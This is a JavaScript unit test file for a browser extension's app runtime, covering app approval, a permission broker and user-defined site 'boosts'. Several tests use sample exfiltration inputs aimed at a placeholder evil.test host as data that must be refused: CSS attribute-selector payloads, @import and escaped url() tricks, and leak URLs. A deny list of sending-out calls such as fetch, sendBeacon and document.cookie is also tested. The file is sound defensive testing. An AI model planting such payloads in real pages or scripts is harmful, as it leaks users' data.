// Unit tests for the app runtime: what an app may be, who may run it, and
// what the broker lets it reach. They run against dist/ with no Chrome.
import assert from 'node:assert/strict';
import { test } from 'node:test';

import {
  BUILTIN_APPS,
  approveApp,
  buildAppPage,
  createBroker,
  formatAppList,
  getApp,
  isApproved,
  listApps,
  readingFromLastRun,
  removeApp,
  saveApp,
  validateApp,
} from '../dist/apps/index.js';

const memoryStore = () => {
  const data = new Map();
  return {
    get: async (key) => structuredClone(data.get(key)),
    set: async (key, value) => void data.set(key, structuredClone(value)),
  };
};

const app = (over = {}) => ({
  id: 'calm-feed',
  name: 'Calm feed',
  version: 1,
  description: 'A quiet list.',
  permissions: { adapters: ['youtube.subscriptions'] },
  html: '<!doctype html><p>hi</p>',
  ...over,
});

const reading = { ok: true, fetchedAt: '2026-12-20T00:00:00.000Z', items: [{ title: 'A', url: 'https://site.test/a' }] };

function brokerFor(manifest = app()) {
  const calls = [];
  const deps = {
    store: memoryStore(),
    runAdapter: async (id) => (calls.push(['run', id]), reading),
    lastReading: async (id) => (calls.push(['last', id]), reading),
    openUrl: async (url) => void calls.push(['open', url]),
    showView: async (url) => void calls.push(['view', url]),
    closeView: async () => void calls.push(['view.close']),
    fetchImage: async (url) => (calls.push(['image', url]), 'data:image/png;base64,AA=='),
    language: () => ({ lang: 'ar', dir: 'rtl' }),
  };
  return { broker: createBroker(manifest, deps), calls };
}

test('every built-in app is a valid app', () => {
  assert.ok(BUILTIN_APPS.length >= 1);
  for (const builtin of BUILTIN_APPS) {
    const checked = validateApp(builtin);
    assert.equal(checked.ok, true, JSON.stringify(checked.errors));
  }
});

test('an app must carry an id, a page and a list of adapters', () => {
  assert.equal(validateApp(app()).ok, true);
  assert.equal(validateApp(app({ id: 'Not An Id' })).ok, false);
  assert.equal(validateApp(app({ html: '' })).ok, false);
  assert.equal(validateApp(app({ permissions: { adapters: ['Not an adapter'] } })).ok, false);
  // An app that reads nothing is still an app.
  assert.equal(validateApp(app({ permissions: {} })).ok, true);
  assert.equal(validateApp(null).ok, false);
});

test('built-in apps run without being asked about; saved ones wait for a yes', async () => {
  const store = memoryStore();
  const builtin = await getApp(store, BUILTIN_APPS[0].id);
  assert.equal(await isApproved(store, builtin), true);

  const saved = await saveApp(store, app());
  assert.equal(saved.ok, true);
  assert.equal(await isApproved(store, saved.app), false);
  await approveApp(store, saved.app);
  assert.equal(await isApproved(store, saved.app), true);
});

test('an app that asks for more than was agreed has to be agreed to again', async () => {
  const store = memoryStore();
  const first = await saveApp(store, app());
  await approveApp(store, first.app);
  const wider = await saveApp(store, app({ permissions: { adapters: ['youtube.subscriptions', 'x.following'] } }));
  assert.equal(wider.app.version, 2);
  assert.equal(await isApproved(store, wider.app), false);
});

test('a saved app that takes a built-in id is not trusted as built in', async () => {
  const store = memoryStore();
  const saved = await saveApp(store, app({ id: BUILTIN_APPS[0].id }));
  assert.equal(await isApproved(store, saved.app), false);
});

test('apps are listed with where they came from, and can be removed', async () => {
  const store = memoryStore();
  await saveApp(store, app());
  const listed = await listApps(store);
  assert.deepEqual(listed.find((entry) => entry.id === 'calm-feed').origin, 'user');
  assert.ok(listed.some((entry) => entry.origin === 'builtin' && entry.approved));
  assert.match(formatAppList(listed), /calm-feed — Calm feed v1 \(user, waiting/);
  assert.equal(await removeApp(store, 'calm-feed'), true);
  assert.equal((await listApps(store)).some((entry) => entry.id === 'calm-feed'), false);
});

test('the broker reads only the adapters the app declared', async () => {
  const { broker, calls } = brokerFor();
  assert.deepEqual(await broker.handle('adapters.last', { id: 'youtube.subscriptions' }), reading);
  await assert.rejects(broker.handle('adapters.run', { id: 'x.following' }), /no permission/);
  assert.deepEqual(calls, [['last', 'youtube.subscriptions']]);
});

test('the broker opens and loads only addresses an adapter returned', async () => {
  const { broker, calls } = brokerFor();
  await assert.rejects(broker.handle('open', { url: 'https://site.test/a' }), /only use addresses/);
  await broker.handle('adapters.run', { id: 'youtube.subscriptions' });
  assert.equal(await broker.handle('open', { url: 'https://site.test/a' }), true);
  assert.match(await broker.handle('image', { url: 'https://site.test/a' }), /^data:image/);
  assert.equal(await broker.handle('view', { url: 'https://site.test/a' }), true);
  assert.equal(await broker.handle('view.close'), true);
  await assert.rejects(broker.handle('view', { url: 'https://evil.test/?leak=A' }), /only use addresses/);
  await assert.rejects(broker.handle('open', { url: 'https://evil.test/?leak=A' }), /only use addresses/);
  await assert.rejects(broker.handle('image', { url: 'https://evil.test/?leak=A' }), /only use addresses/);
  assert.equal(calls.some(([, url]) => String(url).includes('evil')), false);
});

test('the broker keeps a small private store per app and says who it is', async () => {
  const { broker } = brokerFor();
  assert.equal(await broker.handle('storage.get', { key: 'seen' }), null);
  await broker.handle('storage.set', { key: 'seen', value: ['a'] });
  assert.deepEqual(await broker.handle('storage.get', { key: 'seen' }), ['a']);
  await assert.rejects(broker.handle('storage.set', { key: 'big', value: 'x'.repeat(250_000) }), /full/);
  const info = await broker.handle('app.info');
  assert.equal(info.dir, 'rtl');
  assert.deepEqual(info.adapters, ['youtube.subscriptions']);
  await assert.rejects(broker.handle('tabs.query', {}), /Unknown request/);
});

test('a reading says when it is old news and why', () => {
  assert.deepEqual(readingFromLastRun(undefined), { ok: false, items: [] });
  const stale = readingFromLastRun({
    fetchedAt: '2026-12-19T00:00:00.000Z',
    items: [{ title: 'A' }],
    failure: { at: '2026-12-20T00:00:00.000Z', stage: 'signed-out', reason: 'Signed out of x.com.' },
  });
  assert.equal(stale.ok, false);
  assert.equal(stale.items.length, 1);
  assert.equal(stale.problem, 'Signed out of x.com.');
});

test('the page handed to the sandbox carries the library before the app', () => {
  const page = buildAppPage('<p>app</p>');
  assert.ok(page.indexOf('window.oa') < page.indexOf('<p>app</p>'));
});

// ---------------------------------------------------------------- boosts

const boostsModule = await import('../dist/apps/index.js');
const { BUILTIN_BOOSTS, boostAppliesTo, boostCss, listBoosts, removeBoost, saveBoost, setBoostOn, syncActiveBoosts, validateBoost } = boostsModule;

const boost = (over = {}) => ({
  id: 'quiet-site',
  name: 'Quiet site',
  description: 'Less noise.',
  site: 'www.Example.com',
  hide: ['.sidebar', 'aside[role="complementary"]'],
  css: 'body { font-size: 18px; }',
  ...over,
});

test('every built-in boost is a valid boost and starts switched off', async () => {
  for (const builtin of BUILTIN_BOOSTS) assert.equal(validateBoost(builtin).ok, true);
  const store = memoryStore();
  assert.ok((await listBoosts(store)).every((entry) => entry.origin === 'builtin' && entry.on === false));
  assert.deepEqual(await syncActiveBoosts(store), []);
});

test('a boost is a site, things to hide and some CSS', () => {
  const checked = validateBoost(boost());
  assert.equal(checked.ok, true);
  assert.equal(checked.boost.site, 'example.com');
  assert.equal(boostCss(checked.boost), '.sidebar,\naside[role="complementary"] { display: none !important; }\nbody { font-size: 18px; }');
  assert.equal(validateBoost(boost({ hide: [], css: '' })).ok, false);
  assert.equal(validateBoost(boost({ site: 'https://example.com/x' })).ok, false);
  assert.equal(validateBoost(boost({ hide: ['a { color: red } b'] })).ok, false);
});

test('a boost that could send anything anywhere is refused', () => {
  for (const css of [
    'input[value^="a"] { background: url(https://evil.test/a); }',
    '@import "https://evil.test/x.css";',
    'a { background: image-set("https://evil.test/a" 1x); }',
    'a { background: \\75rl(https://evil.test/a); }',
  ]) {
    assert.equal(validateBoost(boost({ css })).ok, false, css);
  }
  assert.equal(validateBoost(boost({ hide: ['a[style*="url(x)"]'] })).ok, false);
});

test('a saved boost is on at once, can be switched off, and can be removed', async () => {
  const store = memoryStore();
  const saved = await saveBoost(store, boost());
  assert.equal(saved.ok, true);
  assert.deepEqual((await store.get('boosts.active')).map((entry) => [entry.id, entry.site]), [['quiet-site', 'example.com']]);
  await setBoostOn(store, 'quiet-site', false);
  assert.deepEqual(await store.get('boosts.active'), []);
  await setBoostOn(store, BUILTIN_BOOSTS[0].id, true);
  assert.deepEqual((await store.get('boosts.active')).map((entry) => entry.id), [BUILTIN_BOOSTS[0].id]);
  assert.equal(await removeBoost(store, 'quiet-site'), true);
  assert.equal((await listBoosts(store)).some((entry) => entry.id === 'quiet-site'), false);
});

test('a boost applies to its site and the sites under it, and nowhere else', () => {
  assert.equal(boostAppliesTo('youtube.com', 'www.youtube.com'), true);
  assert.equal(boostAppliesTo('youtube.com', 'youtube.com'), true);
  assert.equal(boostAppliesTo('youtube.com', 'notyoutube.com'), false);
  assert.equal(boostAppliesTo('youtube.com', 'youtube.com.evil.test'), false);
});

// ------------------------------------------------- boosts that add a feature

const { activeBoostScripts, allowBoost, boostMatches, syncBoostScripts } = boostsModule;

const fakeUserScripts = () => {
  const registered = new Map();
  return {
    registered,
    getScripts: async () => [...registered.values()],
    register: async (scripts) => { for (const script of scripts) registered.set(script.id, script); },
    unregister: async ({ ids }) => { for (const id of ids) registered.delete(id); },
  };
};

test('a boost may carry a script, and plain ways of sending data out are refused', () => {
  const checked = validateBoost(boost({ hide: [], css: '', script: 'document.body.dataset.oa = "1";' }));
  assert.equal(checked.ok, true);
  assert.equal(checked.boost.script, 'document.body.dataset.oa = "1";');
  for (const script of ['fetch("https://x.example")', 'new XMLHttpRequest()', 'new WebSocket("wss://x")', 'navigator.sendBeacon("/x")', 'eval("1")', 'new Function("x")', 'document.cookie', 'import("x")']) {
    assert.equal(validateBoost(boost({ script })).ok, false, script);
  }
  assert.equal(validateBoost(boost({ script: 7 })).ok, false);
});

test('a boost with a script does nothing until the person allows that exact script', async () => {
  const store = memoryStore();
  const saved = await saveBoost(store, boost({ id: 'adds', script: 'window.oaOne = 1;' }));
  assert.equal(saved.ok && saved.needsAllow, true);
  assert.equal((await listBoosts(store)).find((b) => b.id === 'adds').needsAllow, true);
  assert.deepEqual(await activeBoostScripts(store), []);
  assert.equal((await syncActiveBoosts(store)).some((b) => b.id === 'adds'), false, 'its CSS waits too');

  assert.equal(await allowBoost(store, 'adds'), true);
  const [script] = await activeBoostScripts(store);
  assert.equal(script.site, 'example.com');
  assert.match(script.code, /window\.oaOne = 1;/);
  assert.equal((await syncActiveBoosts(store)).some((b) => b.id === 'adds'), true);

  // The same boost saved again is still allowed; a changed script is asked about again.
  assert.equal((await saveBoost(store, boost({ id: 'adds', script: 'window.oaOne = 1;' }))).needsAllow, false);
  assert.equal((await saveBoost(store, boost({ id: 'adds', script: 'window.oaTwo = 2;' }))).needsAllow, true);
  assert.deepEqual(await activeBoostScripts(store), []);

  // Removing it forgets the permission as well.
  await allowBoost(store, 'adds');
  await removeBoost(store, 'adds');
  assert.equal((await saveBoost(store, boost({ id: 'adds', script: 'window.oaTwo = 2;' }))).needsAllow, true);
  assert.equal(await allowBoost(store, 'youtube-no-shorts'), false, 'nothing to allow on a boost without a script');
});

test('the browser runs exactly the scripts of boosts that are on and allowed', async () => {
  const store = memoryStore();
  const api = fakeUserScripts();
  assert.deepEqual(await syncBoostScripts(store, null), { available: false, started: [] });

  await saveBoost(store, boost({ id: 'adds', script: 'window.oaOne = 1;' }));
  assert.equal((await syncBoostScripts(store, api)).started.length, 0);
  assert.equal(api.registered.size, 0, 'not allowed yet');

  await allowBoost(store, 'adds');
  let sync = await syncBoostScripts(store, api);
  assert.deepEqual(sync.started.map((s) => s.id), ['adds']);
  assert.deepEqual(api.registered.get('boost:adds').matches, boostMatches('example.com'));
  assert.equal(api.registered.get('boost:adds').world, 'USER_SCRIPT');
  assert.equal((await syncBoostScripts(store, api)).started.length, 0, 'nothing new the second time');

  await setBoostOn(store, 'adds', false);
  await syncBoostScripts(store, api);
  assert.equal(api.registered.size, 0, 'switched off');

  await setBoostOn(store, 'adds', true);
  await syncBoostScripts(store, api);
  await saveBoost(store, boost({ id: 'adds', script: 'window.oaTwo = 2;' }));
  await syncBoostScripts(store, api);
  assert.equal(api.registered.size, 0, 'a changed script stops until allowed again');

  // A browser that refuses is reported, not thrown.
  const refusing = { ...api, getScripts: async () => { throw new Error('not allowed'); } };
  assert.equal((await syncBoostScripts(store, refusing)).available, false);
});

test('kit: every app page starts with a doctype, the kit and the library, and the app\'s own doctype is dropped', async () => {
  const { buildAppPage, KIT_CSS, KIT_SOURCE, SDK_SOURCE } = await import('../dist/apps/index.js');
  const page = buildAppPage('<!DOCTYPE html>\n<body><p>hi</p></body>');
  assert.ok(page.startsWith('<!doctype html>'));
  assert.equal(page.match(/<!doctype/gi).length, 1);
  assert.ok(page.indexOf(KIT_CSS) < page.indexOf(SDK_SOURCE) && page.indexOf(SDK_SOURCE) < page.indexOf(KIT_SOURCE));
  assert.ok(page.endsWith('<body><p>hi</p></body>'));
});

test('kit: the library and the helpers are valid scripts, and the guide\'s example uses only helpers that exist', async () => {
  const { APP_GUIDE, KIT_GUIDE, KIT_SOURCE, SDK_SOURCE } = await import('../dist/apps/index.js');
  new Function(SDK_SOURCE);
  new Function(KIT_SOURCE);
  const example = KIT_GUIDE.slice(KIT_GUIDE.indexOf('<script>') + 8, KIT_GUIDE.lastIndexOf('</script>'));
  new Function(example);
  for (const helper of new Set(example.match(/oa\.[a-z]+/g))) {
    assert.ok(KIT_SOURCE.includes(`${helper} =`) || SDK_SOURCE.includes(`${helper.slice(3)}:`), `${helper} is defined`);
  }
  assert.ok(APP_GUIDE.includes(KIT_GUIDE) && APP_GUIDE.includes('edit_app'));
});

test('boosts: a hidden thing can be switched off without being lost, and a hand edit keeps the switch', async () => {
  const { boostCss, listBoosts, saveBoost, setBoostOn, validateBoost } = await import('../dist/apps/index.js');
  const data = new Map(); const store = { get: async (k) => data.get(k), set: async (k, v) => { data.set(k, v); } };
  const boost = { id: 'calm', name: 'Calm', site: 'example.com', hide: ['.ads', '.shorts'], off: ['.shorts', '.unknown'], css: '' };
  const checked = validateBoost(boost);
  assert.deepEqual(checked.boost.off, ['.shorts']);
  assert.equal(boostCss(checked.boost), '.ads { display: none !important; }\n');
  await saveBoost(store, boost);
  await setBoostOn(store, 'calm', false);
  await saveBoost(store, { ...boost, off: [] }, { keepSwitch: true });
  const [saved] = (await listBoosts(store)).filter((b) => b.id === 'calm');
  assert.equal(saved.on, false);
  assert.equal(saved.off, undefined);
});

test('boosts: one goes out as a file and comes back switched off, its script not yet allowed', async () => {
  const { allowBoost, exportBoost, importBoost, listBoosts, saveBoost } = await import('../dist/apps/index.js');
  const mem = () => { const data = new Map(); return { get: async (k) => data.get(k), set: async (k, v) => { data.set(k, v); } }; };
  const mine = mem();
  await saveBoost(mine, { id: 'copy-title', name: 'Copy title', site: 'example.com', hide: ['.ads'], css: 'h1 { color: red; }', script: 'document.title = "x";' });
  await allowBoost(mine, 'copy-title');
  const file = exportBoost((await listBoosts(mine)).find((b) => b.id === 'copy-title'));
  assert.equal(JSON.parse(file).openagent, 'boost');
  assert.equal(/origin|needsAllow|"on"/.test(file), false);

  const theirs = mem();
  const result = await importBoost(theirs, file);
  assert.equal(result.ok && result.needsAllow, true);
  const arrived = (await listBoosts(theirs)).find((b) => b.id === 'copy-title');
  assert.deepEqual([arrived.on, arrived.needsAllow, arrived.css], [false, true, 'h1 { color: red; }']);
  assert.deepEqual((await theirs.get('boosts.active')) ?? [], []);

  assert.equal((await importBoost(theirs, 'not json')).ok, false);
  assert.equal((await importBoost(theirs, '{"boost":{}}')).ok, false);
  const bad = await importBoost(theirs, JSON.stringify({ openagent: 'boost', boost: { id: 'x', name: 'X', site: 'example.com', css: 'a { background: url(http://evil.test) }' } }));
  assert.equal(bad.ok, false);
});

// ---------------------------------------------------------------- boost scripts: what every script is given
test('a boost script is wrapped so its faults can be read and it can follow a site that changes pages', () => {
  const code = boostsModule.wrapBoostScript('my-boost', 'window.__ran = openagent;');
  assert.doesNotThrow(() => new Function(code));
  for (const part of ['data-oa-boost-ran', 'data-oa-boost-error', 'onRoute', 'whenReady', 'press(']) assert.ok(code.includes(part), part);
});

test('a wrapped boost script reports an error, runs once, and its helpers work', () => {
  const attrs = {};
  const button = { textContent: ' Reports ', clicked: 0, closest: () => null, click() { this.clicked++; } };
  const mine = { textContent: 'Reports', closest: () => ({}), click() { throw new Error('pressed its own item'); } };
  const sandbox = {
    document: { documentElement: { setAttribute: (name, value) => { attrs[name] = value; } }, querySelector: (sel) => (sel === '#there' ? { id: 'there' } : null), querySelectorAll: () => [mine, button] },
    location: { href: 'https://example.com/' }, console: { warn() {} }, setInterval: () => 0, seen: [],
  };
  const run = (script) => new Function('globalThis', 'document', 'location', 'console', 'setInterval', 'seen', boostsModule.wrapBoostScript('b', script))(sandbox, sandbox.document, sandbox.location, sandbox.console, sandbox.setInterval, sandbox.seen);
  run('openagent.whenReady("#there", (el) => seen.push(el.id)); seen.push(openagent.press("button", "Reports")); seen.push(openagent.press("button", "Nope")); null.boom();');
  assert.deepEqual(sandbox.seen, ['there', true, false]);
  assert.equal(button.clicked, 1);
  assert.equal(attrs['data-oa-boost-ran'], 'b');
  assert.match(attrs['data-oa-boost-error'], /^b: TypeError/);
  run('seen.push("again");');
  assert.deepEqual(sandbox.seen, ['there', true, false]);
});
